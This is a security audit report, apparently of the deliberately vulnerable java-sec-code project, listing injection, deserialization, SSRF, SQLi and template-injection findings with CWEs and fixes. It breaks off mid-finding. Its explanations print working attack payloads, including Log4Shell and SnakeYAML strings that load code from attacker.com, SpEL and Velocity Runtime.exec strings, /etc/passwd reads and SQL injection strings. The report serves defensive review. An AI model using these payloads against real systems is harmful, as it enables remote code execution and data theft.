
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Java RMI endpoint exposes unsafe deserialization of untrusted data
- **File**: `src/main/java/org/joychou/RMI/Server.java:20`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```java
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The application starts an RMI registry on port 1099 and exports a remote object with no authentication, transport-level protection, or object-deserialization restrictions. Any client that can reach port 1099 can send arbitrary Java serialized objects as part of the RMI protocol handshake (e.g., using tools like `ysoserial` against the registry or the remote object invocation path). If the process runs on a JDK that lacks RMI deserialization filters (pre-JEP 290, i.e., before Java 8u121 for the registry endpoint) or lacks appropriate `ObjectInputFilter`/`java.rmi.server.useCodebaseOnly` hardening, an attacker can achieve remote code execution by submitting a crafted serialized payload. Because the service is bound to the default interface with no access control, the impact is unauthenticated RCE on the host running this server. Mitigations: upgrade to a patched JDK, configure strict `ObjectInputFilter`s, restrict network access to the registry, or use a secured transport (e.g., TLS with client authentication) if RMI is required at all.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
public String codeInject(String filepath) throws IOException {

    String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
    ProcessBuilder builder = new ProcessBuilder(cmdList);
    builder.redirectErrorStream(true);
    Process process = builder.start();
    return WebUtils.convertStreamToString(process.getInputStream());
}
```
- **Explanation**: The unvalidated, attacker-controlled `filepath` query parameter is concatenated into a command string that is passed to `sh -c`. Any shell metacharacters are interpreted by the shell, so a request like `GET /codeinject?filepath=/tmp;cat /etc/passwd` (or `$(whoami)`, backticks, `|`, etc.) executes arbitrary commands with the privileges of the application process. Since the command output is returned directly in the HTTP response, this is a fully exploitable remote code execution with output feedback.

### [CRITICAL] OS Command Injection via `Host` header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
String host = request.getHeader("host");
logger.info(host);
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-controlled `Host` request header is concatenated into a command executed via `sh -c` without any validation. A request to `/codeinject/host` with `Host: hacked by joychou;cat /etc/passwd` (headers may also be smuggled with `X-Forwarded-Host` depending on proxy setup) injects arbitrary shell commands. The process output is echoed back in the response, giving the attacker direct command execution and result retrieval — full RCE.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected arbitrary Origin with credentials in CORS configuration
- **File**: `src/main/java/org/joychou/controller/Cors.java:26-31`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
@GetMapping("/vuln/origin")
public String vuls1(HttpServletRequest request, HttpServletResponse response) {
    String origin = request.getHeader("origin");
    response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
    response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
    return info;
}
```
- **Explanation**: The `Origin` request header is reflected verbatim into the `Access-Control-Allow-Origin` response header, combined with `Access-Control-Allow-Credentials: true`. An attacker hosting `evil.com` can make a victim's browser issue a cross-origin request to `/cors/vuln/origin` (the victim's session cookie is attached because credentials are allowed) and read the full response, since the browser sees `Access-Control-Allow-Origin: http://evil.com` with credentials permitted. This breaks the same-origin policy and enables theft of any authenticated user data served by this endpoint (and by this pattern generally: user profiles, tokens, PII).

### [LOW] Wildcard CORS policy on `/cors/vuln/setHeader`
- **File**: `src/main/java/org/joychou/controller/Cors.java:33-38`
- **CWE**: CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)
- **Evidence**:
```java
@GetMapping("/vuln/setHeader")
public String vuls2(HttpServletResponse response) {
    // 后端设置Access-Control-Allow-Origin为*的情况下，跨域的时候前端如果设置withCredentials为true会异常
    response.setHeader("Access-Control-Allow-Origin", "*");
    return info;
}
```
- **Explanation**: The endpoint returns `Access-Control-Allow-Origin: *`, allowing JavaScript on any website to read the response cross-origin. The impact here is limited because the wildcard value prevents credentialed (cookie-based) cross-origin reads, and the returned data is a static, non-sensitive string — but it is still an overly permissive CORS configuration that would leak any sensitive data if the handler were later changed to return user-specific information.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie leading to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:46-50`
- **CWE**: CWE-502
- **Evidence**:
```java
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The `/deserialize/rememberMe/vuln` endpoint deserializes a Base64 value taken directly from an attacker-controlled cookie (`rememberMe`) with a plain `ObjectInputStream` and no class filtering. Any attacker with HTTP access can supply a serialized gadget chain (e.g., ysoserial `CommonsCollections5` as noted in the file's own comments, since the application ships a vulnerable commons-collections version) to execute arbitrary commands on the server — full unauthenticated RCE.

### [CRITICAL] Polymorphic deserialization via Jackson `enableDefaultTyping` leading to RCE
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-94`
- **CWE**: CWE-502
- **Evidence**:
```java
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `/deserialize/jackson` endpoint enables `DefaultTyping` on the `ObjectMapper` and deserializes a fully attacker-supplied request parameter. With default typing enabled, JSON input can specify `["class.name", {...}]` to instantiate arbitrary classes from the classpath, enabling known Jackson polymorphic deserialization gadget chains (e.g., JNDI-based gadgets such as `JndiRealmFactory`, hinted at in the commented payload at line 87) resulting in remote code execution, unauthenticated.

### [MEDIUM] Deserialization protection relies solely on a blacklist
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:76`
- **CWE**: CWE-502
- **Evidence**:
```java
AntObjectInputStream in = new AntObjectInputStream(bytes);  // throw InvalidClassException
```
- **Explanation**: The `/deserialize/rememberMe/security` endpoint still deserializes attacker-controlled cookie data, guarding it only with `AntObjectInputStream`, which enforces a blocklist of known dangerous classes. Blacklist-based deserialization filters are routinely bypassed by gadget classes not yet on the list (the file's own comment acknowledges only the commons-collections `InvokerTransformer` case). Any class in the application's classpath absent from the blacklist can be used as a gadget. A deny-by-default allowlist (`ObjectInputFilter` with an explicit permitted set of classes) or avoiding native deserialization of untrusted input entirely is required.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson insecure deserialization of attacker-controlled JSON (autoType)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
public String Deserialize(@RequestBody String params) {
    try {
        // 将post提交的string转换为json
        JSONObject ob = JSON.parseObject(params);
        return ob.get("name").toString();
    } catch (Exception e) {
        return e.toString();
    }
}
```
- **Explanation**: The endpoint takes the raw POST body and passes it directly to Fastjson's `JSON.parseObject()`. If the deployed Fastjson version allows autoType (versions < 1.2.25 by default, later versions when `autoTypeSupport`/`safeMode` is not configured to block it, or via known autoType bypass gadgets up to ~1.2.68), an attacker can supply a JSON payload with an `@type` key to instantiate arbitrary classes and trigger their setters/getters. Classic gadgets such as `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` (as demonstrated by the hardcoded exploit payload in the same class, which uses `Feature.SupportNonPublicField`) or `JdbcRowSetImpl` (JNDI injection) lead to unauthenticated remote code execution. Impact is full server compromise. Remediation: upgrade Fastjson to a patched version (≥ 1.2.83), enable `safeMode`, and never parse untrusted input with autoType-capable parsers; the test endpoint should be removed entirely.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Unrestricted path traversal in file upload allows arbitrary file write
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
byte[] bytes = file.getBytes();
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The endpoint `POST /file/upload` uses the client-supplied `file.getOriginalFilename()` directly in the destination path without any sanitization. An attacker can supply a filename such as `../../../../etc/cron.d/pwn` or `../../webapps/app/shell.jsp` to write arbitrary file content anywhere the application user has write permission. This leads to remote code execution in typical deployments (e.g., writing a JSP/webshell into a served directory, overwriting cron jobs, SSH `authorized_keys`, or application configuration files). The user-facing message at line 66 even reflects the written path back to the attacker, confirming successful placement.

### [HIGH] Path traversal in picture upload allows arbitrary file write/deletion
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
String fileName = multifile.getOriginalFilename();
String Suffix = fileName.substring(fileName.lastIndexOf("."));
...
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Although the suffix whitelist and image-content check restrict file type, the filename is still concatenated into the destination path unvalidated. A filename like `../../home/user/.bashrc.png` (or `../../../etc/cron.d/task.png`) passes the suffix check (`.png`), and if the content is a valid image the file is written outside `/tmp/`. Additionally, the failure paths call `deleteFile(filePath)` (lines 107, 125, 136, 148) with the same attacker-controlled traversing path, so an attacker can delete arbitrary files on the filesystem (e.g., configuration files or libraries) by submitting an invalid "picture" with a traversal filename. Impact: arbitrary file write (limited to image content, still exploitable for overwriting files where image bytes cause harm or where extensions are irrelevant) and arbitrary file deletion, which can lead to denial of service or compromise of other components.

### [LOW] Predictable/race-prone temp file handling via static field
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-367
- **Evidence**:
```java
private static String randomFilePath = "";
...
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
...
deleteFile(randomFilePath);
```
- **Explanation**: The temp file path is stored in a shared static field. Under concurrent requests, one thread's `deleteFile(randomFilePath)` can operate on another request's temp file, leaving a partially validated attacker-supplied file on disk in `/tmp/` that would otherwise have been deleted. A local attacker monitoring `/tmp/` could also race the temp file creation. This weakens the integrity of the upload validation chain rather than being directly exploitable remotely, hence LOW severity.

## src/main/java/org/joychou/controller/Jwt.java

### [HIGH] JWT signature is not verified when parsing the token
- **File**: `src/main/java/org/joychou/controller/Jwt.java:60`
- **CWE**: CWE-347
- **Evidence**:
```
@GetMapping("/getName")
public String getNickname(@CookieValue(COOKIE_NAME) String user_cookie) {
    String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
    return "Current jwt user is " + nickname;
}
```
- **Explanation**: The `USER_COOKIE` value is fully attacker-controlled (cookies can be set by an attacker, e.g., via a subdomain or a script on the same site). It is passed to `JwtUtils.getNicknameByJavaJwt`, which (in java-sec-code's `JwtUtils`) uses `JWT.decode(token)` — a decode-only operation that performs **no signature verification**. An attacker can forge an arbitrary JWT (e.g., with `{"username":"admin"}`) signed with any key, or even an unsigned/`alg:none`-style crafted token, place it in the `USER_COOKIE` cookie, and the application will accept the claimed identity without ever validating the HMAC signature against the server's secret. This is an authentication/authorization bypass: any identity in the token is trusted, so the nickname (used as the user identity, as shown by `createToken` which embeds `request.getUserPrincipal().getName()`) is completely forgeable. The token must be verified with the signing key (e.g., `JWT.require(Algorithm.HMAC256(key)).build().verify(token)`) before any claim is trusted.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4j JNDI lookup RCE (Log4Shell) via unsanitized request parameter
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement) / CWE-502-adjacent JNDI injection
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The attacker-controlled `token` request parameter is passed directly to the Log4j 2 logger. On vulnerable Log4j versions (2.0-beta9 through 2.14.1, before 2.15.0/2.17.0 fixes), Log4j performs JNDI lookups on `${...}` expressions in logged messages. An attacker sends a request such as `/log4j?token=${jndi:ldap://attacker.com/Exploit}`, causing the server to fetch and load a remote object from the attacker-controlled LDAP/RMI server, resulting in unauthenticated remote code execution (CVE-2021-44228). The code comment itself confirms the application runs a vulnerable Log4j version ("Fix: Update log4j to latest version") and that the JNDI lookup is triggered by default at error level. Impact is full server compromise. Remediation: upgrade Log4j to ≥ 2.17.1 (or apply vendor-patched build), and never log raw user input through a message-lookup-capable logger.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal – Arbitrary File Read via `filepath` Parameter
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
```
combined with:
```java
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
    return new String(Base64.encodeBase64(data));
}
```
- **Explanation**: The user-supplied `filepath` request parameter is passed directly, without any validation or sanitization, to `getImgBase64()`, which resolves it against the current working directory and reads the file's contents with `Files.readAllBytes()`. An attacker can supply traversal sequences such as `GET /path_traversal/vul?filepath=../../../../../etc/passwd` (as noted in the code's own comment) or an absolute path like `/etc/shadow` (absolute paths bypass the working-directory context entirely since `new File("/etc/passwd")` ignores the CWD). The file contents are returned base64-encoded in the HTTP response, giving unauthenticated arbitrary file read on the server. This can lead to disclosure of configuration files containing credentials, hardcoded secrets, source code, and potentially SSH keys or the application's own `pom.xml`/property files. The `/path_traversal/sec` endpoint does apply `SecurityUtil.pathFilter()` filtering and is not reported here, but the vulnerable endpoint remains fully exposed.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Arbitrary Code Execution via QLExpress Expression Injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:22-26`
- **CWE**: CWE-95 (Improper Neutralization of Directives in Dynamically Evaluated Code)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
System.out.println(express);
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint takes the raw request body and passes it directly to `runner.execute()` without any sandboxing or restriction. QLExpress is a fully-featured expression/script language that can instantiate arbitrary classes and invoke arbitrary methods, so an attacker can achieve remote code execution. The code comment in the file itself demonstrates the exploit: loading a remote class via `new java.net.URLClassLoader([new java.net.URL(url)])` and calling `loadClass(...).newInstance()`, which executes attacker-controlled bytecode from an attacker-hosted URL. Alternatively, `Runtime.getRuntime().exec("...")` can be invoked directly to run OS commands, resulting in full server compromise.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via `Runtime.exec`
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
@GetMapping("/runtime/exec")
public String CommandExec(String cmd) {
    Runtime run = Runtime.getRuntime();
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec()`. An attacker sends `GET /rce/runtime/exec?cmd=id` (or any shell command, e.g. `cmd=/bin/sh -c $@| sh . echo whoami` to exploit exec's tokenization) to execute arbitrary operating-system commands on the server with the privileges of the application, resulting in full server compromise and command output being returned in the HTTP response.

### [CRITICAL] OS Command Injection via `ProcessBuilder`
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
Process p = processBuilder.start();
```
- **Explanation**: Although `ProcessBuilder` is used with an argument array (which normally prevents shell metacharacter injection), the attacker-controlled `cmd` is handed to `/bin/sh -c`, so arbitrary shell syntax is interpreted: `GET /rce/ProcessBuilder?cmd=whoami` or `?cmd=cat /etc/passwd`. This yields arbitrary command execution on the host and the command output is returned to the attacker.

### [CRITICAL] Remote Code Execution via ScriptEngine `load()` of Attacker-Controlled URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The `jsurl` request parameter is interpolated into a `load("<url>")` script that is passed to the Nashorn JS engine. `load()` fetches and executes JavaScript from the given URL with full access to Java classes, so an attacker hosts a script containing e.g. `java.lang.Runtime.getRuntime().exec("...")` and sends `GET /rce/jscmd?jsurl=http://attacker.com/payload.js`, achieving arbitrary remote code execution on the server. The URL string is also not sanitized for quotes, allowing injection of arbitrary JS statements directly.

### [CRITICAL] Unsafe SnakeYAML Deserialization Leading to RCE
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```java
@GetMapping("/vuln/yarm")
public void yarm(String content) {
    Yaml y = new Yaml();
    y.load(content);
}
```
- **Explanation**: `new Yaml()` (without `SafeConstructor`) allows instantiation of arbitrary Java classes through YAML global tags (`!!javax.script.ScriptEngineManager`, `!!java.net.URLClassLoader`, etc.). An attacker sends a crafted YAML payload such as `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker.com/yaml-payload.jar"]]]]` to `GET /rce/vuln/yarm?content=...`, causing the server to load a remote jar and execute attacker-defined code during class instantiation. (The `/sec/yarm` endpoint using `SafeConstructor` is the correct mitigation and is not flagged.)

### [CRITICAL] Arbitrary Code Execution via GroovyShell Evaluation of User Input
- **File**: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```java
@GetMapping("groovy")
public void groovyshell(String content) {
    GroovyShell groovyShell = new GroovyShell();
    groovyShell.evaluate(content);
}
```
- **Explanation**: The raw `content` request parameter is evaluated as a Groovy script. Groovy scripts run with full JVM privileges, so an attacker sends `GET /rce/groovy?content="whoami".execute()` (or any Java/Groovy code) to execute arbitrary code on the server, leading to complete compromise.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via string concatenation in JDBC Statement
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
// sqli vuln code
Statement statement = con.createStatement();
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The user-controlled `username` request parameter is concatenated directly into the SQL query executed via `Statement`. An attacker can send e.g. `?username=' OR '1'='1` to dump all users (including password hashes returned to the response), or use UNION/stacked payloads to exfiltrate arbitrary table data from the database. The result set (usernames and passwords) is returned directly in the HTTP response, making exploitation trivially verifiable.

### [CRITICAL] SQL Injection despite use of PreparedStatement (no placeholder)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149-153`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
...
ResultSet rs = st.executeQuery();
```
- **Explanation**: `PreparedStatement` only protects against SQL injection when values are bound via `?` placeholders. Here the attacker-controlled `username` is concatenated into the SQL string before preparation, so the query remains injectable, e.g. `?username=joychou' or 'a'='a` bypasses the WHERE clause and returns all user credentials in the response.

### [HIGH] SQL Injection through MyBatis mapper (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:181-184`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln01")
public List<User> mybatisVuln01(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln01(username);
}
```
- **Explanation**: The raw request parameter is passed to `findByUserNameVuln01`, which (per the documented generated query `select * from users where username = 'joychou' or '1'='1'`) interpolates the value via MyBatis `${}` string substitution instead of `#{}` parameter binding. An attacker can inject `' or '1'='1` to enumerate all users or craft UNION-based payloads to extract arbitrary data.

### [HIGH] SQL Injection through MyBatis mapper in LIKE clause (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:191-194`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/vuln02")
public List<User> mybatisVuln02(@RequestParam("username") String username) {
    return userMapper.findByUserNameVuln02(username);
}
```
- **Explanation**: The parameter is interpolated unsafely into a `LIKE '%...%'` clause in the mapper (generated query: `where username like '%joychou' or '1'='1%'`). Because the quote is closed before the wildcard, an attacker can break out of the string and append arbitrary SQL (e.g. `' or '1'='1` or UNION SELECT), retrieving all user records including password fields.

### [HIGH] SQL Injection in ORDER BY clause via MyBatis mapper (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:201-204`
- **CWE**: CWE-89
- **Evidence**:
```
@GetMapping("/mybatis/orderby/vuln03")
public List<User> mybatisVuln03(@RequestParam("sort") String sort) {
    return userMapper.findByUserNameVuln03(sort);
}
```
- **Explanation**: The `sort` parameter is concatenated into the `ORDER BY` clause in the mapper (`order by ${sort}`), where bind parameters cannot be used. Since ORDER BY injection cannot use simple boolean tautologies, attackers typically exploit it with conditional error-based or time-based payloads (e.g. `sort=if(substring(user(),1,1)='r',1,sleep(5))`) to blind-exfiltrate data, or with `id desc--` to alter query behavior as shown in the endpoint's own documentation.

## src/main/java/org/joychou/controller/SSRF.java

### [HIGH] Server-Side Request Forgery (SSRF) with arbitrary protocol support via `URLConnection`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:44-47`
- **CWE**: CWE-918
- **Evidence**:
```java
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The user-supplied `url` parameter is passed directly to `HttpUtils.URLConnection` (which uses `new URL(url).openConnection()`) with no validation or whitelist. The Javadoc confirms supported protocols include `file`, `ftp`, `jar`, `netdoc` as well as `http`/`https`. An attacker can request `file:///etc/passwd` to read arbitrary local files, or `http://169.254.169.254/latest/meta-data/` to steal cloud instance credentials from the metadata service, and can pivot into the internal network. The response body is returned to the attacker, making this a fully readable (non-blind) SSRF.

### [HIGH] Server-Side Request Forgery (SSRF) and arbitrary file read via `openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-130`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/openStream")
public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
    ...
    URL u = new URL(url);
    int length;
    byte[] bytes = new byte[1024];
    inputStream = u.openStream(); // send request
    outputStream = response.getOutputStream();
    while ((length = inputStream.read(bytes)) > 0) {
        outputStream.write(bytes, 0, length);
    }
```
- **Explanation**: The raw `url` parameter is used to construct a `java.net.URL` whose stream is streamed straight back in the HTTP response, with no scheme or host validation. `?url=file:///etc/passwd` (as the comment itself notes) reads arbitrary files from the server; `http://` URLs against internal hosts (metadata services, internal admin panels, Redis over HTTP, etc.) exfiltrate internal service responses. Because the content is copied into the response, this is a fully readable SSRF/file-disclosure primitive.

### [HIGH] Server-Side Request Forgery (SSRF) via `HttpURLConnection`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: The unvalidated `url` parameter is fetched with `HttpURLConnection`, which follows redirects by default. An attacker can scan and interact with internal services and cloud metadata endpoints; the response body is returned to the caller, allowing full read of internal content. Redirect-following additionally allows bypassing any naive scheme/host check applied before the request by redirecting to `file://` or internal addresses.

### [HIGH] Server-Side Request Forgery (SSRF) via Apache HttpAsyncClient
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: The user-controlled `url` is fetched with `HttpAsyncClients` with no SSRF protection (no hook, no whitelist, no IP filtering). An attacker can force the server to issue arbitrary HTTP requests to internal hosts and read the responses, enabling internal network scanning, interaction with internal-only APIs, and theft of cloud metadata credentials. Redirects are followed by default, permitting bypass of any upstream front-end filtering.

### [HIGH] Server-Side Request Forgery (SSRF) via RestTemplate without internal-host protection
- **File**: `src/main/java/org/joychou/controller/SSRF.java:277-290`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/restTemplate/vuln1")
public String RestTemplateUrlBanRedirects(String url){
    ...
    return httpService.RequestHttpBanRedirects(url, headers);
}

@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    ...
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: Both endpoints pass the attacker-controlled `url` straight into `RestTemplate` requests. Even `vuln1` only disables redirect following (`RequestHttpBanRedirects`) — neither endpoint validates the destination host against a whitelist nor blocks private/internal IP ranges. An attacker can therefore request internal services (e.g., `http://127.0.0.1:8080/...`, `http://169.254.169.254/...`) and retrieve the response bodies, yielding readable SSRF into the internal network.

### [HIGH] Server-Side Request Forgery (SSRF) via Hutool `HttpUtil.get`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The unvalidated `url` parameter is fetched with Hutool's `HttpUtil.get` and the body returned to the attacker. No scheme restriction, host whitelist, or private-IP filtering is applied, so an attacker can read internal HTTP services and cloud metadata endpoints, and scan the internal network from the server's position.

### [MEDIUM] SSRF protection bypass via DNS rebinding (TOCTOU between check and request)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918
- **Evidence**:
```java
@GetMapping("/dnsrebind/vuln")
public String DnsRebind(String url) {
    java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
    if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
        return "Dangerous url";
    }
    return HttpUtil.get(url);
}
```
- **Explanation**: The endpoint attempts a mitigation by resolving the hostname in `checkSSRFWithoutRedirect` and validating the resolved IP, but then lets `HttpUtil.get(url)` perform a **second, independent DNS resolution** at request time. An attacker controlling a DNS server can make the first lookup return a public IP (passing the check) and the second lookup return `127.0.0.1`, an internal IP, or the metadata address `169.254.169.254`, defeating the check entirely (classic time-of-check-to-time-of-use DNS rebinding). The explicit JVM-wide negative-cache TTL change also degrades security globally rather than protecting this request. Impact: readable SSRF into the internal network despite the validation logic.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    Velocity.init();
    ...
    StringWriter swOut = new StringWriter();
    Velocity.evaluate(context, swOut, "test", template);
}
```
- **Explanation**: The user-supplied `template` request parameter is passed directly to `Velocity.evaluate()`, which evaluates it as a Velocity template. An attacker can inject Velocity directives and reflection-based expressions to execute arbitrary code, e.g. `#set($e="e");$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("open -a Calculator")` (as documented in the code's own comment). This yields full remote code execution on the server: command execution, data exfiltration, or a full system compromise. The endpoint requires no authentication, making it trivially exploitable by any attacker with network access. The fix, as noted in the code, is to avoid `Velocity.evaluate` with untrusted input entirely.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:24-28`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
@RequestMapping("/spel/vuln1")
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The user-supplied `value` request parameter is parsed and evaluated directly as a SpEL expression with no sanitization. An attacker can send `GET /spel/vuln1?value=T(java.lang.Runtime).getRuntime().exec("calc")` to execute arbitrary operating-system commands on the server, resulting in full remote code execution (CWE-78 via SpEL injection).

### [CRITICAL] SpEL Expression Injection via StandardEvaluationContext leading to Remote Code Execution
- **File**: `src/main/java/org/joychou/controller/SpEL.java:35-42`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
@RequestMapping("spel/vuln2")
public String spel_vuln2(String value) {
    StandardEvaluationContext context = new StandardEvaluationContext();
    SpelExpressionParser parser = new SpelExpressionParser();
    Expression expression = parser.parseExpression(value, new TemplateParserContext());
    Object x = expression.getValue(context);    // trigger vulnerability point
    return x.toString();
}
```
- **Explanation**: The user-controlled `value` parameter is parsed as a SpEL template and evaluated with a `StandardEvaluationContext`, which permits full access to types, constructors, and method invocation. An attacker sends `GET /spel/vuln2?value=#{T(java.lang.Runtime).getRuntime().exec('calc')}` to execute arbitrary commands on the host, achieving unauthenticated remote code execution.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect via Spring `redirect:` prefix with user-controlled input
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-33`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/redirect")
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The `url` request parameter is concatenated directly to the Spring `redirect:` view prefix with no validation or whitelist check. An attacker can craft a link such as `/urlRedirect/redirect?url=https://evil.example.com/phish` and the server issues a redirect to the attacker-controlled site. Because the redirect originates from a trusted domain, it is effective for phishing, and it can also be abused to bypass URL-based access controls or to pass a victim's token/fragment to an external server.

### [HIGH] Open Redirect via user-controlled `Location` header
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:43-45`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
